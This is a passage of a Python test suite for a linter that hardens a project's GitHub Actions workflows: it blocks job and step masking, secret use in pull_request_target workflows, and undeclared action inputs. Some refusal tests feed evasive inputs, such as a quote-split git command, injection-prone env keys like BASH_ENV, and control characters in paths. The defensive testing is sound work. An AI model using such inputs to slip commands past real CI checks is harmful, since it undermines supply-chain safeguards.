                        [bash, "--norc", "--noprofile", "-c", f"printf '%s\\0' {w}"],
                        capture_output=True, cwd=tmp, check=False, env={"HOME": tmp},
                    ).stdout
                    self.assertEqual(out, w.encode() + b"\0")
        self.assertEqual(set(word), set("abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_.,=/:+@-"))

    # ---- a verdict-bearing step cannot be masked -------------------------

    def test_masked_tool_step_is_refused(self) -> None:
        for extra, key in (
            ("if: always()\n", "if:"),
            ("if: false\n", "if:"),
            ("if: ${{ github.event_name == 'push' }}\n", "if:"),
            ("continue-on-error: true\n", "continue-on-error:"),
            ("continue-on-error: false\n", "continue-on-error:"),
            ("continue-on-error: ${{ true }}\n", "continue-on-error:"),
        ):
            self.job_refused(
                f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL, extra),
                "step 'Verify' names", "but is not itself one of", f"with {key}",
            )

    def test_advisory_tool_admits_only_literal_continue_on_error_true(self) -> None:
        self.job_accepted(
            f"- uses: {_CHECKOUT}\n"
            + _run("Classify", "python3 .github/ci/release_only.py", "continue-on-error: true\n")
        )
        for extra in ("continue-on-error: ${{ true }}\n", "continue-on-error: 'true'\n", "if: always()\n"):
            self.job_refused(
                f"- uses: {_CHECKOUT}\n" + _run("Classify", "python3 .github/ci/release_only.py", extra),
                "step 'Classify' names", "but is not itself one of",
            )

    def test_masked_setup_step_before_the_tool_is_refused(self) -> None:
        for pre in (
            f"- name: Pre\n  uses: {_CHECKOUT}\n  if: false\n",
            f"- name: Pre\n  uses: {_CHECKOUT}\n  continue-on-error: true\n",
            f"- name: Pre\n  uses: {_SETUP_PY}\n  if: false\n  with:\n    python-version: '3.12'\n",
            f"- name: Pre\n  uses: {_SETUP_PY}\n  continue-on-error: true\n  with:\n    python-version: '3.12'\n",
            _run("Pre", _LIVE_PIP, "continue-on-error: true\n"),
            _run("Pre", _LIVE_PIP, "if: false\n"),
        ):
            self.job_refused(pre + _run("Verify", _TOOL), "step 'Verify'", "after step 'Pre'")

    # ---- a verdict-bearing job cannot be masked ---------------------------

    _OUTPUT = "python3 .github/ci/deterministic_checks_output.py"
    _ADVISORY = "python3 .github/ci/release_only.py"
    _JOB_MASKS = (
        ("if: always()\n", "if:"),
        ("if: false\n", "if:"),
        ("if: true\n", "if:"),
        ("if: ${{ github.event_name == 'push' }}\n", "if:"),
        ("continue-on-error: true\n", "continue-on-error:"),
        ("continue-on-error: false\n", "continue-on-error:"),
        ("continue-on-error: ${{ true }}\n", "continue-on-error:"),
    )

    def test_job_level_masking_on_a_verdict_job_is_refused(self) -> None:
        for job, key in self._JOB_MASKS:
            self.job_refused(
                f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL),
                f"with a job {key}", "verify-manifest.py", "reports success", job=job,
            )

    def test_job_level_masking_on_an_advisory_job_is_refused(self) -> None:
        # Its outputs steer other jobs' `if:`; a skipped job leaves them unset.
        for job, key in self._JOB_MASKS:
            self.job_refused(
                f"- uses: {_CHECKOUT}\n" + _run("Classify", self._ADVISORY, "continue-on-error: true\n"),
                f"with a job {key}", job=job,
            )

    def test_job_level_if_with_an_output_and_a_verdict_tool_is_refused(self) -> None:
        self.job_refused(
            f"- uses: {_CHECKOUT}\n" + _run("Emit", self._OUTPUT) + _run("Verify", _TOOL),
            "with a job if:", "verify-manifest.py", job="if: always()\n",
        )

    def test_output_tool_terminal_job_admits_a_job_if(self) -> None:
        for job in ("if: github.event_name == 'pull_request'\n", "if: ${{ failure() }}\n"):
            self.job_accepted(
                f"- uses: {_CHECKOUT}\n  with:\n    sparse-checkout: .github/ci\n"
                + _run("Emit", self._OUTPUT) + _run("Act", "echo acting"),
                job=job,
            )

    def test_output_tool_job_refuses_continue_on_error(self) -> None:
        for job in ("continue-on-error: true\n", "continue-on-error: ${{ true }}\n"):
            self.job_refused(
                f"- uses: {_CHECKOUT}\n" + _run("Emit", self._OUTPUT),
                "with a job continue-on-error:", job=job,
            )

    def test_output_tool_step_admits_no_step_masking(self) -> None:
        for extra in ("if: always()\n", "continue-on-error: true\n"):
            self.job_refused(
                f"- uses: {_CHECKOUT}\n" + _run("Emit", self._OUTPUT, extra),
                "step 'Emit' names", "but is not itself one of",
            )

    def test_masked_output_job_that_another_job_needs_is_refused(self) -> None:
        self.fx.workflow(
            "t.yml",
            "name: t\non: push\njobs:\n"
            "  t:\n    runs-on: ubuntu-latest\n    if: always()\n    steps:\n"
            f"      - uses: {_CHECKOUT}\n"
            f"      - name: Emit\n        run: {self._OUTPUT}\n"
            "  u:\n    runs-on: ubuntu-latest\n    needs: [t]\n    steps:\n"
            "      - name: Echo\n        run: echo hi\n",
        )
        self.assertRefused("job 't'", "job(s) ['u'] need it", "skips its dependents")

    def test_verdict_job_needing_a_skipped_job_is_refused(self) -> None:
        self.fx.workflow(
            "t.yml",
            "name: t\non: push\njobs:\n"
            "  s:\n    runs-on: ubuntu-latest\n    if: false\n    steps:\n"
            "      - name: Echo\n        run: echo hi\n"
            "  t:\n    runs-on: ubuntu-latest\n    needs: [s]\n    steps:\n"
            f"      - uses: {_CHECKOUT}\n"
            f"      - name: Verify\n        run: {_TOOL}\n",
        )
        self.assertRefused("job 't'", "with needs", "['s']")

    def test_verdict_job_needing_a_job_that_needs_a_skipped_job_is_refused(self) -> None:
        self.fx.workflow(
            "t.yml",
            "name: t\non: push\njobs:\n"
            "  u:\n    runs-on: ubuntu-latest\n    if: false\n    steps:\n"
            "      - name: Echo\n        run: echo hi\n"
            "  s:\n    runs-on: ubuntu-latest\n    needs: [u]\n    steps:\n"
            "      - name: Echo\n        run: echo hi\n"
            "  t:\n    runs-on: ubuntu-latest\n    needs: [s]\n    steps:\n"
            f"      - uses: {_CHECKOUT}\n"
            f"      - name: Verify\n        run: {_TOOL}\n",
        )
        self.assertRefused("job 't'", "with needs", "['s']")

    def test_advisory_job_needing_a_skipped_job_is_refused(self) -> None:
        self.fx.workflow(
            "t.yml",
            "name: t\non: push\njobs:\n"
            "  s:\n    runs-on: ubuntu-latest\n    if: false\n    steps:\n"
            "      - name: Echo\n        run: echo hi\n"
            "  t:\n    runs-on: ubuntu-latest\n    needs: [s]\n    steps:\n"
            f"      - uses: {_CHECKOUT}\n"
            "      - name: Classify\n        run: python3 .github/ci/release_only.py\n",
        )
        self.assertRefused("job 't'", "with needs", "['s']")

    def test_terminal_output_job_admits_needs(self) -> None:
        # The one role whose job admits a job `if:` also admits `needs:`, as
        # long as no job needs it in turn.
        self.fx.workflow(
            "t.yml",
            "name: t\non: push\njobs:\n"
            "  s:\n    runs-on: ubuntu-latest\n    steps:\n"
            "      - name: Echo\n        run: echo hi\n"
            "  t:\n    runs-on: ubuntu-latest\n    needs: [s]\n    if: failure()\n    steps:\n"
            f"      - uses: {_CHECKOUT}\n        with:\n          sparse-checkout: .github/ci\n"
            f"      - name: Emit\n        run: {self._OUTPUT}\n",
        )
        self.assertEqual(self.fx.errors(), [])

    # A VERDICT or ADVISORY job admits no `needs:` at all (see `ToolJob`'s
    # docstring): any non-empty `needs:` on such a job is refused whether or
    # not its ancestor chain carries an `if:`.

    # ---- the tool job's shape: closed keys, a literal budget --------------

    def test_tool_job_key_outside_the_allowlist_is_refused(self) -> None:
        for job, key in (
            ("strategy:\n  matrix:\n    x: [1, 2]\n", "strategy"),
            ("strategy:\n  fail-fast: false\n", "strategy"),
            ("concurrency: t\n", "concurrency"),
            ("environment: prod\n", "environment"),
        ):
            self.job_refused(
                f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL),
                f"with a job {key}:", "outside the tool job keys", job=job,
            )

    def test_tool_job_environment_is_admitted_only_in_its_keyed_job(self) -> None:
        def admin(job_id: str, env: str) -> str:
            return (
                "name: t\non:\n  schedule:\n    - cron: '30 4 * * *'\npermissions:\n  contents: read\n"
                f"jobs:\n  {job_id}:\n    runs-on: ubuntu-latest\n    environment: {env}\n    steps:\n"
                + textwrap.indent(f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL), "      ")
            )

        self.fx.workflow("ruleset-admin-read.yml", admin("ruleset-admin-read", "ruleset-admin-read"))
        self.assertEqual(self.fx.errors(), [])
        for fname, job_id, env in (
            ("ruleset-admin-read.yml", "ruleset-admin-read", "prod"),
            ("ruleset-admin-read.yml", "ruleset-admin-read", "null"),
            ("ruleset-admin-read.yml", "other", "ruleset-admin-read"),
            ("other.yml", "ruleset-admin-read", "ruleset-admin-read"),
        ):
            with self.subTest(fname=fname, job_id=job_id, env=env):
                self.fx.workflow("ruleset-admin-read.yml", "")
                self.fx.workflow(fname, admin(job_id, env))
                self.assertRefused("with a job environment:", "outside the tool job keys")
                os.remove(os.path.join(self.fx.root, "workflows", fname))

    def test_tool_job_timeout_must_be_a_positive_integer_literal(self) -> None:
        for value in ("0", "-1", "${{ 0 }}", "${{ 30 }}", "true", "1.5", "'5'"):
            self.job_refused(
                f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL),
                "with a job timeout-minutes:", "not a positive integer literal",
                job=f"timeout-minutes: {value}\n",
            )
        self.job_accepted(f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL), job="timeout-minutes: 10\n")

    def test_step_timeout_must_be_a_positive_integer_literal(self) -> None:
        for value in ("0", "${{ 0 }}", "true", "'5'"):
            extra = f"timeout-minutes: {value}\n"
            self.job_refused(
                f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL, extra),
                "step 'Verify' names", "timeout-minutes", "not a positive integer literal",
            )
            self.job_refused(
                f"- name: Pre\n  uses: {_CHECKOUT}\n  {extra}" + _run("Verify", _TOOL),
                "step 'Verify'", "after step 'Pre'",
            )
        self.job_accepted(
            f"- uses: {_CHECKOUT}\n  timeout-minutes: 5\n" + _run("Verify", _TOOL, "timeout-minutes: 10\n")
        )

    def test_unicode_digit_runner_label_is_refused(self) -> None:
        for runs_on in ("ubuntu-\u0662\u0664", "ubuntu-24.\u0660\u0664", "ubuntu-\uff12\uff14"):
            self.assertIsNone(workflow_steps.RunnerLabel.parse(runs_on))
            self.job_refused(
                f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL),
                "not one literal GitHub-hosted Ubuntu label", runs_on=runs_on,
            )
        for runs_on in ("ubuntu-latest", "ubuntu-24.04", "ubuntu-22.04-arm", "ubuntu-24.04-arm64"):
            self.job_accepted(f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL), runs_on=runs_on)

    def test_role_masking_is_exhaustive_and_verdicts_admit_none(self) -> None:
        self.assertEqual(set(workflow_steps.ROLE_MASKING), set(shared_mod.ToolRole))
        for masking in workflow_steps.ROLE_MASKING.values():
            self.assertLessEqual(masking.step | masking.job, shared_mod.MASKING_KEYS)
            self.assertNotIn("if", masking.step)
            self.assertNotIn("continue-on-error", masking.job)
        verdict = workflow_steps.ROLE_MASKING[shared_mod.ToolRole.VERDICT]
        self.assertEqual(verdict.step | verdict.job, frozenset())
        self.assertIs(shared_mod.tool_role("verify-manifest.py", ()), shared_mod.ToolRole.VERDICT)

    def test_step_scoped_event_keys_are_refused_outside_one_step(self) -> None:
        for key in ("MERGE_GROUP_BASE_SHA", "RUN_ID"):
            self.job_accepted(f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL, f"env:\n  {key}: x\n"))
            self.job_refused(f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL), "job env", key, job=f"env:\n  {key}: x\n")
            self.job_refused(f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL), key, top=f"env:\n  {key}: x\n")
        for near in ("RUN_IDS", "run_id", "MERGE_GROUP_BASE", "MERGE_GROUP_BASE_SHA_", "GITHUB_RUN_ID"):
            self.job_refused(f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL, f"env:\n  {near}: x\n"), "step 'Verify'", near)

    def test_lane_tool_roles_are_pinned(self) -> None:
        self.assertIs(shared_mod.tool_role("change_class.py", ("--code",)), shared_mod.ToolRole.ADVISORY)
        self.assertIs(shared_mod.tool_role("rerun_policy.py", ("--decide",)), shared_mod.ToolRole.OUTPUT)
        self.assertIs(shared_mod.tool_role("rerun_policy.py", ("--lint",)), shared_mod.ToolRole.VERDICT)
        for verdict, argv in (("prose_guard.py", ()), ("e2e_shard.py", ("--plan",)),
                              ("nightly_green.py", ("--verdict",)), ("check_required_set.py", ("--fetch",))):
            self.assertIs(shared_mod.tool_role(verdict, argv), shared_mod.ToolRole.VERDICT, verdict)
        self.assertTrue(tool_invocations.maintainer_tool("check_required_set.py", ("--render-put", "/tmp/rs.json")))
        self.assertFalse(tool_invocations.maintainer_tool("check_required_set.py", ("--fetch",)))
        self.assertTrue(tool_invocations.maintainer_tool("generate_wiring.py", ("--write",)))
        self.assertIs(shared_mod.tool_role("generate_wiring.py", ("--check",)), shared_mod.ToolRole.VERDICT)
        for name, argv in (("verify-manifest.py", ("--help",)), ("check_required_set.py", ("--write",)),
                           ("generate_wiring.py", ("--write",)),
                           ("strict_yaml.py", ()), ("new.py", ())):
            self.assertIsNone(shared_mod.tool_role(name, argv), (name, argv))
        for name, argv in tool_invocations.MAINTAINER_TOOLS:
            self.assertNotIn(argv, shared_mod.TOOL_INVOCATIONS.get(name, {}), name)

    def test_advisory_classifier_admits_no_job_if_or_step_if(self) -> None:
        run = "python3 .github/ci/change_class.py --code"
        self.job_accepted(f"- uses: {_CHECKOUT}\n" + _run("Classify", run, "continue-on-error: true\n"))
        self.job_refused(f"- uses: {_CHECKOUT}\n" + _run("Classify", run, "if: always()\n"), "step 'Classify'", "no if:")
        self.job_refused(f"- uses: {_CHECKOUT}\n" + _run("Classify", run), "with a job if:", job="if: always()\n")

    def test_live_masked_tool_jobs_parse_as_output_jobs(self) -> None:
        errors: list[str] = []
        wfs = {wf.fname: wf for wf in _load(model.REPO_ROOT, errors).workflows}
        self.assertEqual(errors, [])
        for fname, job_id, masking in (
            ("ci.yml", "cancel-on-cheap-red", {"if"}),
            ("rerun-failed-once.yml", "rerun", {"if"}),
            ("ci.yml", "changes", set()),
        ):
            with self.subTest(job=job_id):
                wf = wfs[fname]
                job = next(j for j in wf.jobs if j.job_id == job_id)
                jloc = f"{fname}: job {job_id!r}"
                parsed = workflow_steps.ToolJob.parse(wf, job, shared_mod._typed_steps(job.raw, jloc, errors), jloc, model.REPO_ROOT)
                self.assertIsInstance(parsed, workflow_steps.ToolJob, parsed)
                self.assertEqual(parsed.masking, masking)

    # ---- a closed shape's with: is literal --------------------------------

    def test_expression_in_a_closed_with_is_refused(self) -> None:
        for pre in (
            f"- name: Pre\n  uses: {_SETUP_PY}\n  with:\n    python-version: ${{{{ github.head_ref }}}}\n",
            f"- name: Pre\n  uses: {_CHECKOUT}\n  with:\n    sparse-checkout: ${{{{ inputs.paths }}}}\n",
            f"- name: Pre\n  uses: {_CHECKOUT}\n  with:\n    fetch-depth: '${{{{ inputs.d }}}}'\n",
            f"- name: Pre\n  uses: {_CHECKOUT}\n  with:\n    fetch-depth: [1]\n",
            f"- name: Pre\n  uses: {_CHECKOUT}\n  with:\n    ref: ${{{{ github.event_name == 'push' && '0' || '1' }}}}\n",
            f"- name: Pre\n  uses: {_CHECKOUT}\n  with:\n    fetch-depth: ${{{{ github.head_ref == 'x' && '0' || '1' }}}}\n",
            f"- name: Pre\n  uses: {_CHECKOUT}\n  with:\n    fetch-depth: ${{{{ github.event_name == 'push' && inputs.d || '1' }}}}\n",
            f"- name: Pre\n  uses: {_CHECKOUT}\n  with:\n    fetch-depth: ${{{{ github.event_name == 'push' && '0' || '1' }}}} ${{{{ inputs.d }}}}\n",
            f"- name: Pre\n  uses: {_CHECKOUT}\n  with:\n    fetch-depth: ${{{{ github.event_name == 'push' && 'x' || '1' }}}}\n",
            f"- name: Pre\n  uses: {_CHECKOUT}\n  with:\n    fetch-depth: |\n      ${{{{ github.event_name == 'push' && '0' || '1' }}}}\n",
            f"- name: Pre\n  uses: {_SETUP_PY}\n  with:\n    fetch-depth: ${{{{ github.event_name == 'push' && '0' || '1' }}}}\n",
            f"- name: Pre\n  uses: {_CHECKOUT}\n  with:\n    fetch-depth:\n",
        ):
            self.job_refused(pre + _run("Verify", _TOOL), "step 'Verify'", "after step 'Pre'")

    def test_literal_closed_with_passes(self) -> None:
        self.job_accepted(
            f"- uses: {_CHECKOUT}\n  with:\n    fetch-depth: 2\n    persist-credentials: false\n"
            f"- uses: {_SETUP_PY}\n  with:\n    python-version: 3.12\n"
            + _run("Verify", _TOOL)
        )

    def test_event_keyed_fetch_depth_passes(self) -> None:
        self.job_accepted(
            f"- uses: {_CHECKOUT}\n  with:\n"
            f"    fetch-depth: ${{{{ github.event_name == 'merge_group' && '0' || '2' }}}}\n"
            + _run("Verify", _TOOL)
        )

    # ---- a working directory is a typed plain path ------------------------

    def test_working_directory_with_a_control_character_is_refused_before_the_filesystem(self) -> None:
        for wd in ("a\x00b", "a\rb", "a\x1bb", "a b", "sub\n"):
            with self.subTest(wd=wd):
                self.assertEqual(
                    workflow_steps.WorkingDir.parse(wd, self.fx.repo),
                    "holds a control or non-printing character",
                )

    def test_working_directory_with_a_tilde_has_its_own_refusal(self) -> None:
        for wd in ("~", "~/x", "a/~b", "GITHUB~1"):
            with self.subTest(wd=wd):
                self.assertIn("`~` component", str(workflow_steps.WorkingDir.parse(wd, self.fx.repo)))
            self.job_refused(
                _run("Build", "cargo build", f"working-directory: {json.dumps(wd)}\n"), "`~` component",
            )

    def test_non_string_working_directory_is_refused(self) -> None:
        for wd, kind in (("5", "int"), ("[a]", "list"), ("{a: b}", "dict"), ("true", "bool")):
            self.job_refused(
                _run("Build", "cargo build", f"working-directory: {wd}\n"), f"is not a string ({kind})",
            )
            self.job_refused(
                _run("Build", "cargo build"), f"is not a string ({kind})",
                job=f"defaults:\n  run:\n    working-directory: {wd}\n",
            )

    def test_plain_working_directory_parses(self) -> None:
        self.assertEqual(workflow_steps.WorkingDir.parse("src/x", self.fx.repo), workflow_steps.WorkingDir("src/x"))

    # ---- a tool job's defaults and workflow env ---------------------------

    def test_tool_job_under_a_non_bash_default_shell_is_refused(self) -> None:
        for shell in ("pwsh", "sh", "python"):
            self.job_refused(
                f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL),
                "job defaults.run.shell", "a tool run is read as bash",
                job=f"defaults:\n  run:\n    shell: {shell}\n",
            )
            self.job_refused(
                f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL),
                "workflow defaults.run.shell", "a tool run is read as bash",
                top=f"defaults:\n  run:\n    shell: {shell}\n",
            )

    def test_unadmitted_workflow_env_key_in_a_tool_job_is_refused(self) -> None:
        for key in ("FOO", "gh_token", "BASH_ENV", "PYTHONSTARTUP"):
            self.job_refused(
                f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL),
                "workflow env", key, "outside the tool env allowlist",
                top=f"env:\n  {key}: x\n",
            )


class TestHeadFreeExemption(unittest.TestCase):
    """Check 7 over a head-free workflow (`head_free`): its workspace holds no
    checkout, so the ordering rule's step half and the write scan are not
    asked of it — and no other workflow earns that."""

    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self.fx = WorkflowFixture(self._tmp.name)

    def errors(self, content: str) -> list[str]:
        self.fx.workflow("prt.yml", content)
        return self.fx.errors()

    def assertRefused(self, content: str, *needles: str) -> None:
        errors = self.errors(content)
        for needle in needles:
            self.assertTrue(any(needle in e for e in errors), f"expected {needle!r} in {errors}")

    def test_fixture_names_the_tree(self) -> None:
        self.assertIn(".github/ci/trust_roots.py", _PRT_TREE)
        self.assertNotIn("contents/x?", _PRT_TREE)

    def test_head_free_workflow_naming_the_tree_passes(self) -> None:
        self.assertEqual(self.errors(_PRT_TREE), [])

    def test_live_trust_root_diff_passes(self) -> None:
        with open(os.path.join(model.REPO_ROOT, "workflows", "trust-root-diff.yml")) as f:
            live = f.read()
        self.assertIn(".github/ci/trust_roots.py", live)
        self.assertEqual(self.errors(live), [])

    def test_live_workspaces(self) -> None:
        errors: list[str] = []
        wfs = {wf.fname: wf.workspace for wf in _load(model.REPO_ROOT, errors).workflows}
        self.assertEqual(errors, [])
        self.assertEqual(sorted(f for f, w in wfs.items() if w is model.Workspace.NONE), ["trust-root-diff.yml"])
        self.assertIs(wfs["ci.yml"], model.Workspace.CHECKOUT)

    def test_leading_checkout_revokes_the_exemption(self) -> None:
        bad = _PRT_TREE.replace("    steps:\n", f"    steps:\n      - name: Checkout\n        uses: {_CHECKOUT}\n")
        self.assertRefused(bad, _NOT_CLOSED)

    def test_trailing_checkout_revokes_the_exemption(self) -> None:
        self.assertRefused(_PRT_TREE + f"      - uses: {_CHECKOUT}\n", _NOT_CLOSED)

    def test_git_revokes_the_exemption(self) -> None:
        bad = _PRT_TREE.replace("set -euo pipefail", "set -euo pipefail\n          git fetch origin")
        self.assertRefused(bad, _NOT_CLOSED)

    def test_quote_split_git_revokes_the_exemption(self) -> None:
        bad = _PRT_TREE.replace("set -euo pipefail", 'set -euo pipefail\n          g""it fetch origin')
        self.assertRefused(bad, _NOT_CLOSED)

    def test_write_scan_runs_once_the_exemption_is_revoked(self) -> None:
        bad = _PRT_TREE.replace(
            "set -euo pipefail", "set -euo pipefail\n          git init\n          cp x .github/ci/y.py"
        )
        self.assertRefused(bad, _WRITES_TREE, _NOT_CLOSED)

    def test_secrets_revokes_the_exemption(self) -> None:
        bad = _PRT_TREE.replace("${{ github.token }}", "${{ secrets.GITHUB_TOKEN }}")
        self.assertRefused(bad, _NOT_CLOSED)

    def test_pull_request_workflow_naming_the_tree_refused(self) -> None:
        bad = _PRT_TREE.replace("  pull_request_target:\n", "  pull_request:\n")
        self.assertNotIn("pull_request_target", bad)
        self.assertRefused(bad, _NOT_CLOSED, _WRITES_TREE)

    def test_push_workflow_naming_the_tree_refused(self) -> None:
        bad = _PRT_TREE.replace("  pull_request_target:\n    types: [opened, synchronize]\n", "  push:\n")
        self.assertNotIn("pull_request_target", bad)
        self.assertRefused(bad, _NOT_CLOSED, _WRITES_TREE)

    def test_job_masking_refused(self) -> None:
        for key in ("continue-on-error: true", "if: github.event_name == 'merge_group'"):
            with self.subTest(key=key):
                bad = _PRT_TREE.replace("    runs-on: ubuntu-latest\n", f"    runs-on: ubuntu-latest\n    {key}\n")
                self.assertRefused(bad, "a skipped or failure-ignored job")

    def test_job_needs_refused(self) -> None:
        bad = _PRT_TREE.replace("    runs-on: ubuntu-latest\n", "    runs-on: ubuntu-latest\n    needs: other\n")
        bad += "  other:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo ok\n"
        self.assertRefused(bad, "with needs: ['other']")

    def test_self_hosted_runner_refused(self) -> None:
        bad = _PRT_TREE.replace("    runs-on: ubuntu-latest\n", "    runs-on: self-hosted\n")
        self.assertRefused(bad, "not one literal GitHub-hosted Ubuntu label")

    def test_job_services_refused(self) -> None:
        bad = _PRT_TREE.replace(
            "    runs-on: ubuntu-latest\n",
            "    runs-on: ubuntu-latest\n    services:\n      db:\n        image: postgres@sha256:" + "0" * 64 + "\n",
        )
        self.assertRefused(bad, "with a job services:")

    def test_workflow_defaults_shell_refused(self) -> None:
        bad = _PRT_TREE.replace("jobs:\n", "defaults:\n  run:\n    shell: sh\njobs:\n")
        self.assertRefused(bad, "defaults.run.shell")


class TestActionInputs(unittest.TestCase):
    """Check 24: every `with:` key is an input its pinned action declares,
    proven from the content-addressed objects of the pinned commit; every
    record is refused unless it re-hashes and re-walks to exactly that pin."""

    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self.fx = WorkflowFixture(os.path.join(self._tmp.name, "repo"))
        self.records = os.path.join(self._tmp.name, "ci", "action-metadata")
        # The fixture actions (`vendor/vm`, at the root and the two subpaths
        # the walk tests use) are classified as saving no cache.
        free = {("vendor/vm", ""), ("vendor/vm", "sub/dir"), ("vendor/vm", "sub/gone")}
        patch = mock.patch.object(cache_keys, "CACHE_FREE", cache_keys.CACHE_FREE | free)
        patch.start()
        self.addCleanup(patch.stop)

    def record(self, pin: _PinObjects, owner: str = "vendor", repo: str = "vm", text: str | None = None) -> str:
        path = os.path.join(self.records, owner, repo, f"{pin.sha}.json")
        _write(path, pin.text() if text is None else text)
        return path

    def step(self, uses: str, with_: str = "") -> None:
        body = f"        with:\n{textwrap.indent(with_, '          ')}" if with_ else ""
        self.fx.workflow(
            "ci.yml",
            f"on: push\njobs:\n  j:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: {uses}\n{body}",
        )

    def errors(self, script_actions: dict | None = None) -> list[str]:
        scratch: list[str] = []
        wfs = _load(self.fx.root, scratch)
        actions = check_workflow_steps(wfs, scratch)
        errors: list[str] = []
        workflow_steps.check_action_inputs(
            wfs, actions, errors, records_dir=self.records, script_actions={} if script_actions is None else script_actions
        )
        return errors

    def assertRefused(self, kind: str, *needles: str, script_actions: dict | None = None) -> None:
        errors = self.errors(script_actions)
        hits = [e for e in errors if e.endswith(f"[{kind}]") and all(n in e for n in needles)]
        self.assertTrue(hits, (kind, needles, errors))

    def proven_step(self, with_: str, pin: _PinObjects | None = None, path: str = "") -> _PinObjects:
        pin = pin or _PinObjects()
        self.record(pin)
        self.step(f"vendor/vm{path}@{pin.sha}", with_)
        return pin

    # ---- step `with:` keys against the proven inputs ----

    def test_declared_keys_pass(self) -> None:
        self.proven_step("sync-time: false\nrun: echo\n")
        self.assertEqual(self.errors(), [])

    def test_undeclared_key_refused_naming_the_declared_inputs(self) -> None:
        self.proven_step("synctime: false\n")
        self.assertRefused("ACTION_INPUT_UNDECLARED", "with.synctime", "declared: ['run', 'sync-time', 'token', 'usesh']")

    def test_case_variant_refused_naming_the_declared_spelling(self) -> None:
        self.proven_step("Sync-Time: false\n")
        self.assertRefused("ACTION_INPUT_CASE_VARIANT", "with.Sync-Time", "'sync-time'")

    def test_fold_equal_key_pair_refused(self) -> None:
        self.proven_step("sync-time: false\nSYNC-TIME: false\n")
        self.assertRefused("ACTION_INPUT_CASE_VARIANT", "fold equal")

    def test_required_input_without_default_must_be_passed(self) -> None:
        yml = _VM_DECL.replace("    default: ${{ github.token }}\n", "")
        self.proven_step("run: echo\n", _PinObjects(yml))
        self.assertRefused("ACTION_INPUT_REQUIRED_MISSING", "'token'")
        self.proven_step("run: echo\ntoken: x\n", _PinObjects(yml))
        self.assertEqual(self.errors(), [])

    def test_required_input_with_default_may_be_left_out(self) -> None:
        self.proven_step("run: echo\n")
        self.assertEqual(self.errors(), [])

    def test_deprecated_input_refused(self) -> None:
        self.proven_step("usesh: true\n")
        self.assertRefused("ACTION_INPUT_DEPRECATED", "with.usesh")

    def test_non_string_key_refused(self) -> None:
        self.proven_step("1: x\n")
        self.assertRefused("ACTION_INPUT_UNDECLARED", "is not a string")

    def test_with_on_a_run_step_refused(self) -> None:
        self.fx.workflow(
            "ci.yml", "on: push\njobs:\n  j:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo\n        with:\n          a: b\n"
        )
        self.assertRefused("ACTION_INPUT_UNDECLARED", "runs no action")

    # ---- cache writers: every cache-declaring action is modelled ----

    def test_unmodelled_cache_input_refused(self) -> None:
        for name in ("cache-dir", "Save-Cache", "nocache"):
            with self.subTest(name=name):
                yml = _VM_DECL.replace("inputs:\n", f"inputs:\n  {name}:\n    description: c\n")
                self.proven_step("run: echo\n", _PinObjects(yml))
                self.assertRefused("CACHE_WRITER_UNMODELLED", "'vendor/vm@", f"[{name!r}]")

    def test_modelled_cache_action_passes(self) -> None:
        yml = _VM_DECL.replace("inputs:\n", "inputs:\n  cache-dir:\n    description: c\n")
        row = cache_keys.CacheWriter("vendor/vm", (("cache-dir", None),), key_model=cache_keys.KeyModel.FORCED_OFF)
        with mock.patch.dict(cache_keys.CACHE_WRITERS, {("vendor/vm", "*"): row}):
            self.proven_step("run: echo\n", _PinObjects(yml))
            self.assertEqual(self.errors(), [])

    def test_unclassified_action_refused(self) -> None:
        with mock.patch.object(cache_keys, "CACHE_FREE", frozenset()):
            self.proven_step("run: echo\n")
            self.assertRefused("CACHE_WRITER_UNMODELLED", "'vendor/vm@", "`CACHE_FREE`")
        # A row classifies one subpath, not its siblings.
        self.proven_step("run: echo\n", _PinObjects(subpath=("sub", "other")), "/sub/other")
        self.assertRefused("CACHE_WRITER_UNMODELLED", "'vendor/vm/sub/other@", "`CACHE_FREE`")

    def test_cache_free_action_declaring_a_cache_input_refused(self) -> None:
        yml = _VM_DECL.replace("inputs:\n", "inputs:\n  cache-dir:\n    description: c\n")
        self.proven_step("run: echo\n", _PinObjects(yml))
        self.assertRefused("CACHE_WRITER_UNMODELLED", "'vendor/vm@", "['cache-dir']")

    def test_cache_writer_row_naming_an_undeclared_input_refused(self) -> None:
        row = cache_keys.CacheWriter("vendor/vm", (("save-if", None),), key_model=cache_keys.KeyModel.FORCED_OFF)
        with mock.patch.dict(cache_keys.CACHE_WRITERS, {("vendor/vm", "*"): row}):
            self.proven_step("run: echo\n")
            self.assertRefused("CACHE_WRITER_ROW_INVALID", "CACHE_WRITERS", "['save-if']")

    def test_live_cache_writers_modelled(self) -> None:
        errors: list[str] = []
        wfs = _load(os.path.dirname(HERE), errors)
        actions = check_workflow_steps(wfs, errors)
        workflow_steps.check_action_inputs(wfs, actions, errors)
        self.assertFalse([e for e in errors if "CACHE_WRITER" in e], errors)

    # ---- records: presence, staleness, names ----

    def test_missing_record_refused_naming_the_write_command(self) -> None:
        self.step(f"vendor/vm@{_PinObjects().sha}", "run: echo\n")
        self.assertRefused("ACTION_METADATA_MISSING", "vendor/vm/", "python3 .github/ci/action_metadata.py --write")

    def test_record_lookup_folds_owner_and_repo(self) -> None:
        pin = _PinObjects()
        self.record(pin)
